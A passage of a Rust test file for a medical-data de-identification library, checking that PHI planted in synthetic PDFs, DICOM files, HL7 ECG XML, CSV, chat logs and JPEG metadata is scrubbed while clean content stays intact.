    pdf.extend_from_slice(
        format!(
            "5 0 obj\n<< /Length {} /Filter /FlateDecode >>\nstream\n",
            s2_zlib.len()
        )
        .as_bytes(),
    );
    pdf.extend_from_slice(&s2_zlib);
    pdf.extend_from_slice(b"\nendstream\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n");

    let res = preflight_and_scrub_pdf(&pdf, &synth_scrub).expect("adjacent flate streams");
    assert!(res.residual_clean, "{:?}", res.reason_codes);
    let out = &res.scrubbed_pdf_bytes;
    let out_lossy = String::from_utf8_lossy(out);
    assert!(
        out_lossy.contains("/Length 12 0 R"),
        "indirect /Length must stay intact"
    );

    let first_start = out.windows(7).position(|w| w == b"stream\n").unwrap() + 7;
    let first_end = first_start
        + out[first_start..]
            .windows(10)
            .position(|w| w == b"\nendstream")
            .unwrap();
    let inf1 = inflate_zlib(&out[first_start..first_end], MAX_PDF_DECOMPRESSED_BYTES).unwrap();
    let inf1_str = String::from_utf8_lossy(&inf1);
    assert!(
        inf1_str.contains(r"Line1\n"),
        "newline escape preserved: {inf1_str}"
    );
    assert!(!inf1_str.contains("Jane Example"), "{inf1_str}");

    let second_search = first_end + 10;
    let second_start = second_search
        + out[second_search..]
            .windows(7)
            .position(|w| w == b"stream\n")
            .unwrap()
        + 7;
    let second_end = second_start
        + out[second_start..]
            .windows(10)
            .position(|w| w == b"\nendstream")
            .unwrap();
    assert_eq!(
        &out[second_start..second_end],
        s2_zlib.as_slice(),
        "clean compressed stream bytes must remain bit-exact"
    );
}

#[test]
fn pdf_hex_octal_metadata_and_aecg_attributes_and_implicit_waveform_are_scrubbed() {
    use flate2::Compression;
    use flate2::write::ZlibEncoder;
    use medscale_pack::multimodal_v4::{MAX_PDF_DECOMPRESSED_BYTES, inflate_zlib};
    use std::io::Write as _;

    // 1. Hex string (`<...> Tj`), octal escape (`John\040Smith`), multiple XMP blocks,
    //    `/CreationDate`, and `/Filter /FlateDecode` with long dict > 512 bytes.
    let hex_phi: String = "Patient Jane Example"
        .as_bytes()
        .iter()
        .map(|b| format!("{b:02X}"))
        .collect();
    let stream_plain = format!("(<41> Jane\\040Smith) Tj <{hex_phi}> Tj");
    let mut enc = ZlibEncoder::new(Vec::new(), Compression::default());
    enc.write_all(stream_plain.as_bytes()).unwrap();
    let stream_zlib = enc.finish().unwrap();

    let pad_comment = "% ".to_owned() + &"a".repeat(600) + "\n";
    let mut pdf = Vec::new();
    pdf.extend_from_slice(
        b"%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Author (Jane Example) /CreationDate (D:20250101120000Z) >>\nendobj\n",
    );
    pdf.extend_from_slice(
        b"<x:xmpmeta>Jane Example 1</x:xmpmeta><x:xmpmeta>Jane Example 2</x:xmpmeta>\n",
    );
    pdf.extend_from_slice(b"4 0 obj\n<< /Filter /FlateDecode\n");
    pdf.extend_from_slice(pad_comment.as_bytes());
    pdf.extend_from_slice(format!("/Length {} >>\nstream\n", stream_zlib.len()).as_bytes());
    pdf.extend_from_slice(&stream_zlib);
    pdf.extend_from_slice(b"\nendstream\nendobj\n%%EOF\n");

    let pdf_res = preflight_and_scrub_pdf(&pdf, &synth_scrub).expect("hardened pdf scrub");
    assert!(pdf_res.residual_clean, "{:?}", pdf_res.reason_codes);
    let out_lossy = String::from_utf8_lossy(&pdf_res.scrubbed_pdf_bytes);
    assert!(!out_lossy.contains("Jane Example"), "{out_lossy}");
    assert!(!out_lossy.contains("20250101120000Z"), "{out_lossy}");
    assert!(out_lossy.contains("/CreationDate ([REDACTED:INFO])"));

    let s_pos = pdf_res
        .scrubbed_pdf_bytes
        .windows(7)
        .position(|w| w == b"stream\n")
        .unwrap()
        + 7;
    let e_pos = s_pos
        + pdf_res.scrubbed_pdf_bytes[s_pos..]
            .windows(10)
            .position(|w| w == b"\nendstream")
            .unwrap();
    let inf = inflate_zlib(
        &pdf_res.scrubbed_pdf_bytes[s_pos..e_pos],
        MAX_PDF_DECOMPRESSED_BYTES,
    )
    .unwrap();
    let inf_str = String::from_utf8_lossy(&inf);
    assert!(
        !inf_str.contains(&hex_phi),
        "hex PHI must be scrubbed: {inf_str}"
    );

    // 2. HL7 aECG XML attributes on self-closing & structured tags.
    let aecg_attr = "<AnnotatedECG><birthTime value=\"19800312\"/><telecom value=\"tel:555-0199\"/><id extension=\"MRN-991\"/><name>Jane Example</name></AnnotatedECG>";
    let (aecg_out, aecg_hits) = scrub_hl7_aecg_xml(aecg_attr, &synth_scrub).expect("aecg attrs");
    assert!(aecg_hits >= 4);
    assert!(!aecg_out.contains("19800312"), "{aecg_out}");
    assert!(!aecg_out.contains("555-0199"), "{aecg_out}");
    assert!(!aecg_out.contains("MRN-991"), "{aecg_out}");
    assert!(!aecg_out.contains("Jane Example"), "{aecg_out}");

    // 3. Implicit-VR (1.2.840.10008.1.2) WaveformSequence (5400,0100) + multi-frame blackout.
    let mut ivr = vec![0u8; 128];
    ivr.extend_from_slice(b"DICM");
    push_evr(&mut ivr, 0x0002, 0x0010, b"UI", b"1.2.840.10008.1.2");
    let push_ivr_bytes = |buf: &mut Vec<u8>, g: u16, e: u16, val: &[u8]| {
        let mut v = val.to_vec();
        if v.len() % 2 == 1 {
            v.push(b' ');
        }
        buf.extend_from_slice(&g.to_le_bytes());
        buf.extend_from_slice(&e.to_le_bytes());
        buf.extend_from_slice(&(v.len() as u32).to_le_bytes());
        buf.extend_from_slice(&v);
    };
    push_ivr_bytes(&mut ivr, 0x0010, 0x0010, b"Example^Jane");
    push_ivr_bytes(&mut ivr, 0x0028, 0x0002, &1u16.to_le_bytes());
    push_ivr_bytes(&mut ivr, 0x0028, 0x0010, &2u16.to_le_bytes());
    push_ivr_bytes(&mut ivr, 0x0028, 0x0011, &2u16.to_le_bytes());
    push_ivr_bytes(&mut ivr, 0x0028, 0x0100, &8u16.to_le_bytes());
    let mut wf_item = Vec::new();
    push_ivr_bytes(&mut wf_item, 0x003A, 0x0020, b"Patient Jane Example ECG");
    push_ivr_bytes(&mut wf_item, 0x0040, 0xA123, b"Dr. Jane Example");
    push_ivr_bytes(&mut wf_item, 0x5400, 0x1010, &[0x55, 0x66, 0x77, 0x88]);
    let mut wf_sq = Vec::new();
    wf_sq.extend_from_slice(&0xFFFEu16.to_le_bytes());
    wf_sq.extend_from_slice(&0xE000u16.to_le_bytes());
    wf_sq.extend_from_slice(&(wf_item.len() as u32).to_le_bytes());
    wf_sq.extend_from_slice(&wf_item);
    push_ivr_bytes(&mut ivr, 0x5400, 0x0100, &wf_sq);
    // 2 frames of 2x2 bytes
    push_ivr_bytes(&mut ivr, 0x7FE0, 0x0010, &[0xAAu8; 8]);

    let ivr_rep = deidentify_dicom_part10(
        &ivr,
        &DicomDeidentifyOptions {
            uid_hmac_secret: "wf-ivr-secret".into(),
            date_shift_days: 0,
            blackout_rects: vec![PixelBlackoutRect {
                x: 0,
                y: 0,
                width: 1,
                height: 1,
            }],
            retain_safe_private_creators: Vec::new(),
        },
        &synth_scrub,
    )
    .expect("implicit vr waveform + multiframe blackout");
    assert!(ivr_rep.residual_clean);
    assert!(ivr_rep.waveform_items_scrubbed >= 2);
    assert!(
        ivr_rep
            .scrubbed_bytes
            .windows(4)
            .any(|w| w == [0x55, 0x66, 0x77, 0x88])
    );
    let out_s = String::from_utf8_lossy(&ivr_rep.scrubbed_bytes);
    assert!(!out_s.contains("Jane Example"), "{out_s}");
    // Frame 0 pixel (0,0) = 0 and Frame 1 pixel (0,0) = 0 in last 8 bytes before trailing tags
    assert!(
        ivr_rep
            .scrubbed_bytes
            .windows(8)
            .any(|w| w == [0x00, 0xAA, 0xAA, 0xAA, 0x00, 0xAA, 0xAA, 0xAA]),
        "all frames must receive pixel blackout"
    );
}

#[test]
fn wave_e_dicom_secret_sequence_and_media_scrubber_hardening() {
    use medscale_pack::multimodal_v4::scrub_jpeg_metadata;

    // 1. Default DICOM de-identification uses a fresh per-run OS-entropy UID secret,
    //    and scrubs generic non-SR/non-waveform nested sequences (e.g. ReferencedStudySequence 0008,1110).
    let mut dcm = vec![0u8; 128];
    dcm.extend_from_slice(b"DICM");
    push_evr_short(
        &mut dcm,
        0x0002,
        0x0010,
        b"UI",
        b"1.2.840.10008.1.2.1".to_vec(),
    );
    push_evr_short(&mut dcm, 0x0008, 0x0018, b"UI", b"1.2.840.999.10".to_vec());

    let mut nested_item = Vec::new();
    push_evr_short(
        &mut nested_item,
        0x0008,
        0x1155,
        b"UI",
        b"1.2.840.999.20".to_vec(),
    );
    push_evr_short(
        &mut nested_item,
        0x0010,
        0x0010,
        b"PN",
        b"Example^Nested".to_vec(),
    );
    push_evr_short(
        &mut nested_item,
        0x0010,
        0x1040,
        b"LO",
        b"99 Secret Rd".to_vec(),
    );
    let mut sq = Vec::new();
    sq.extend_from_slice(&0xFFFEu16.to_le_bytes());
    sq.extend_from_slice(&0xE000u16.to_le_bytes());
    sq.extend_from_slice(&(nested_item.len() as u32).to_le_bytes());
    sq.extend_from_slice(&nested_item);
    push_evr_long(&mut dcm, 0x0008, 0x1110, b"SQ", &sq);

    let rep_a = deidentify_dicom_part10(&dcm, &DicomDeidentifyOptions::default(), &synth_scrub)
        .expect("default run a");
    let rep_b = deidentify_dicom_part10(&dcm, &DicomDeidentifyOptions::default(), &synth_scrub)
        .expect("default run b");
    assert!(rep_a.residual_clean && rep_b.residual_clean);
    assert_ne!(
        rep_a.output_sha256, rep_b.output_sha256,
        "per-run random UID secret must produce distinct outputs"
    );
    let lossy_a = String::from_utf8_lossy(&rep_a.scrubbed_bytes);
    assert!(!lossy_a.contains("Example^Nested"), "{lossy_a}");
    assert!(!lossy_a.contains("99 Secret Rd"), "{lossy_a}");
    assert!(rep_a.uids_remapped >= 2);

    // 2. Tabular CSV and chatlog JSONL use per-run keyed HMAC-SHA256 (16 hex chars, consistent within one call, distinct across calls).
    let csv = "patient_id,glucose\nMRN-42,105\nMRN-42,106\n";
    let csv_a = scrub_tabular_csv(csv, &synth_scrub);
    let csv_b = scrub_tabular_csv(csv, &synth_scrub);
    let rows_a: Vec<&str> = csv_a.scrubbed_csv.lines().collect();
    let tok_a1 = rows_a[1].split(',').next().unwrap();
    let tok_a2 = rows_a[2].split(',').next().unwrap();
    assert_eq!(
        tok_a1, tok_a2,
        "same run must map identical ID consistently"
    );
    assert!(tok_a1.starts_with("ID_NUM_") && tok_a1.len() == "ID_NUM_".len() + 16);
    assert_ne!(csv_a.scrubbed_csv, csv_b.scrubbed_csv);

    let chat = "{\"speaker\":\"Dr. A\",\"content\":\"note 1\"}\n{\"speaker\":\"Dr. A\",\"content\":\"note 2\"}\n";
    let chat_a = scrub_chatlog_jsonl(chat, &synth_scrub);
    let chat_b = scrub_chatlog_jsonl(chat, &synth_scrub);
    let chat_lines_a: Vec<&str> = chat_a.lines().collect();
    let v1: Value = serde_json::from_str(chat_lines_a[0]).unwrap();
    let v2: Value = serde_json::from_str(chat_lines_a[1]).unwrap();
    let u1 = v1["speaker"].as_str().unwrap();
    assert_eq!(u1, v2["speaker"].as_str().unwrap());
    assert!(u1.starts_with("USERNAME_") && u1.len() == "USERNAME_".len() + 16);
    assert_ne!(chat_a, chat_b);

    // 3. JPEG scrubber removes APP1, non-ICC APP2, APP13 IPTC, and COM while keeping APP0, ICC APP2, and APP14.
    let seg = |marker: u8, payload: &[u8]| -> Vec<u8> {
        let mut s = vec![0xFF, marker];
        let len = (payload.len() + 2) as u16;
        s.extend_from_slice(&len.to_be_bytes());
        s.extend_from_slice(payload);
        s
    };
    let mut jpeg = vec![0xFF, 0xD8];
    jpeg.extend(seg(0xE0, b"JFIF\0\x01\x01"));
    jpeg.extend(seg(0xE1, b"Exif\0\0SecretEXIF"));
    jpeg.extend(seg(0xE2, b"MPF\0NonIccApp2"));
    jpeg.extend(seg(0xE2, b"ICC_PROFILE\0\x01\x01iccdata"));
    jpeg.extend(seg(0xED, b"Photoshop 3.0\0IPTC_PHI"));
    jpeg.extend(seg(0xEE, b"Adobe\0"));
    jpeg.extend(seg(0xFE, b"CommentPHI"));
    jpeg.extend([0xFF, 0xD9]);
    jpeg.extend(b"TrailingPostEoiPHI");
    let jpeg_rep = scrub_jpeg_metadata(&jpeg).expect("jpeg scrub");
    assert_eq!(
        jpeg_rep.removed_segments,
        vec!["0xFFE1", "0xFFE2", "0xFFED", "0xFFFE"]
    );
    let clean = &jpeg_rep.clean_bytes;
    assert!(!clean.windows(18).any(|w| w == b"TrailingPostEoiPHI"));
    assert!(!clean.windows(10).any(|w| w == b"SecretEXIF"));
    assert!(
        !clean.windows(11).any(|w| w == b"NonIccApp2\0")
            && !clean.windows(10).any(|w| w == b"NonIccApp2")
    );
    assert!(!clean.windows(8).any(|w| w == b"IPTC_PHI"));
    assert!(!clean.windows(10).any(|w| w == b"CommentPHI"));
    assert!(clean.windows(11).any(|w| w == b"ICC_PROFILE"));
    assert!(clean.windows(5).any(|w| w == b"Adobe"));

    // 4. Multi-scan progressive JPEG strips inter-scan APP1/COM segments AND post-EOI payload.
    let mut prog_jpeg = vec![0xFF, 0xD8];
    prog_jpeg.extend(seg(0xE0, b"JFIF\0\x01\x01"));
    prog_jpeg.extend(seg(0xDA, b"\x01\x01\x00\x00\x00\x00"));
    prog_jpeg.extend_from_slice(b"\x12\xFF\x00\x34\xFF\xD0\x56");
    prog_jpeg.extend(seg(0xE1, b"Exif\0\0InterScanPHI"));
    prog_jpeg.extend(seg(0xFE, b"InterScanCommentPHI"));
    prog_jpeg.extend(seg(0xDA, b"\x01\x01\x00\x01\x3F\x10"));
    prog_jpeg.extend_from_slice(b"\x78\x9A");
    prog_jpeg.extend([0xFF, 0xD9]);
    prog_jpeg.extend(b"TrailingMultiScanPHI");
    let prog_rep = scrub_jpeg_metadata(&prog_jpeg).expect("progressive jpeg scrub");
    assert_eq!(prog_rep.removed_segments, vec!["0xFFE1", "0xFFFE"]);
    assert!(
        !prog_rep
            .clean_bytes
            .windows(12)
            .any(|w| w == b"InterScanPHI")
    );
    assert!(
        !prog_rep
            .clean_bytes
            .windows(19)
            .any(|w| w == b"InterScanCommentPHI")
    );
    assert!(
        !prog_rep
            .clean_bytes
            .windows(20)
            .any(|w| w == b"TrailingMultiScanPHI")
    );
}

#[test]
fn wave_f_dicom_sq_private_collision_missing_tags_and_oob_blackout() {
    let mut dcm = vec![0u8; 128];
    dcm.extend_from_slice(b"DICM");
    push_evr_short(
        &mut dcm,
        0x0002,
        0x0010,
        b"UI",
        b"1.2.840.10008.1.2.1".to_vec(),
    );
    // Top-level private block (0011,0010) belongs to MEDSCALE SAFE, plus missing top-level PHI tags.
    push_evr_short(&mut dcm, 0x0008, 0x0023, b"DA", b"20240501".to_vec());
    push_evr_short(&mut dcm, 0x0008, 0x0033, b"TM", b"142200".to_vec());
    push_evr_short(&mut dcm, 0x0010, 0x1010, b"AS", b"064Y".to_vec());
    push_evr_short(&mut dcm, 0x0011, 0x0010, b"LO", b"MEDSCALE SAFE".to_vec());
    push_evr_short(&mut dcm, 0x0011, 0x1001, b"LO", b"KeepTopSafe".to_vec());
    push_evr_short(&mut dcm, 0x0028, 0x0002, b"US", 1u16.to_le_bytes().to_vec());
    push_evr_short(&mut dcm, 0x0028, 0x0010, b"US", 2u16.to_le_bytes().to_vec());
    push_evr_short(&mut dcm, 0x0028, 0x0011, b"US", 2u16.to_le_bytes().to_vec());
    push_evr_short(&mut dcm, 0x0028, 0x0100, b"US", 8u16.to_le_bytes().to_vec());
    push_evr_long(&mut dcm, 0x0040, 0xA160, b"UT", b"Patient: ExamplePHI");

    // Sequence item reuses slot (0011,0010) for UNSAFE CREATOR -> must be stripped despite top-level match.
    let mut item = Vec::new();
    push_evr_short(&mut item, 0x0011, 0x0010, b"LO", b"UNSAFE CREATOR".to_vec());
    push_evr_short(
        &mut item,
        0x0011,
        0x1001,
        b"LO",
        b"SecretSqPrivatePHI".to_vec(),
    );
    let mut sq = Vec::new();
    sq.extend_from_slice(&0xFFFEu16.to_le_bytes());
    sq.extend_from_slice(&0xE000u16.to_le_bytes());
    sq.extend_from_slice(&(item.len() as u32).to_le_bytes());
    sq.extend_from_slice(&item);
    push_evr_long(&mut dcm, 0x0008, 0x1110, b"SQ", &sq);
    push_evr_long(&mut dcm, 0x7FE0, 0x0010, b"OB", &[0xAA; 4]);

    let rep = deidentify_dicom_part10(
        &dcm,
        &DicomDeidentifyOptions {
            uid_hmac_secret: String::new(),
            date_shift_days: -30,
            blackout_rects: vec![PixelBlackoutRect {
                x: 99,
                y: 99,
                width: 4,
                height: 4,
            }],
            retain_safe_private_creators: vec!["MEDSCALE SAFE".to_owned()],
        },
        &synth_scrub,
    )
    .expect("deidentify collision + oob blackout");
    assert!(rep.residual_clean);
    assert_eq!(rep.blackout_regions_applied, 0);
    assert!(!rep.burned_in_annotation_cleared);
    assert!(!rep.tags_scrubbed.iter().any(|t| t == "(7FE0,0010)"));
    assert_eq!(rep.safe_private_tags_retained, 2);
    let lossy = String::from_utf8_lossy(&rep.scrubbed_bytes);
    assert!(lossy.contains("KeepTopSafe"), "{lossy}");
    assert!(!lossy.contains("SecretSqPrivatePHI"), "{lossy}");
    assert!(!lossy.contains("20240501"), "{lossy}");
    assert!(!lossy.contains("142200"), "{lossy}");
    assert!(!lossy.contains("064Y"), "{lossy}");
    assert!(!lossy.contains("ExamplePHI"), "{lossy}");

    // WaveformSequence (5400,0100) containing PatientBirthDate (0010,0030) must shift/scrub it.
    let mut wf_dob_item = Vec::new();
    push_evr(&mut wf_dob_item, 0x0010, 0x0030, b"DA", b"19800102");
    push_evr(
        &mut wf_dob_item,
        0x003A,
        0x0020,
        b"LO",
        b"Lead I - Jane Example",
    );
    let mut wf_dob_sq = Vec::new();
    wf_dob_sq.extend_from_slice(&0xFFFEu16.to_le_bytes());
    wf_dob_sq.extend_from_slice(&0xE000u16.to_le_bytes());
    wf_dob_sq.extend_from_slice(&(wf_dob_item.len() as u32).to_le_bytes());
    wf_dob_sq.extend_from_slice(&wf_dob_item);

    let mut wf_dcm = vec![0u8; 128];
    wf_dcm.extend_from_slice(b"DICM");
    push_evr(&mut wf_dcm, 0x0002, 0x0010, b"UI", b"1.2.840.10008.1.2.1");
    push_evr(
        &mut wf_dcm,
        0x0008,
        0x0016,
        b"UI",
        b"1.2.840.10008.5.1.4.1.1.9.1.1",
    );
    push_evr(&mut wf_dcm, 0x0008, 0x0018, b"UI", b"1.2.840.9999.9.1");
    wf_dcm.extend_from_slice(&0x5400u16.to_le_bytes());
    wf_dcm.extend_from_slice(&0x0100u16.to_le_bytes());
    wf_dcm.extend_from_slice(b"SQ\x00\x00");
    wf_dcm.extend_from_slice(&(wf_dob_sq.len() as u32).to_le_bytes());
    wf_dcm.extend_from_slice(&wf_dob_sq);

    let wf_rep = deidentify_dicom_part10(
        &wf_dcm,
        &DicomDeidentifyOptions {
            uid_hmac_secret: "medscale-wf-dob-key".into(),
            date_shift_days: -10,
            blackout_rects: Vec::new(),
            retain_safe_private_creators: Vec::new(),
        },
        &synth_scrub,
    )
    .expect("waveform PatientBirthDate");
    let wf_lossy = String::from_utf8_lossy(&wf_rep.scrubbed_bytes);
    assert!(!wf_lossy.contains("19800102"), "{wf_lossy}");
    assert!(!wf_lossy.contains("Jane Example"), "{wf_lossy}");
}
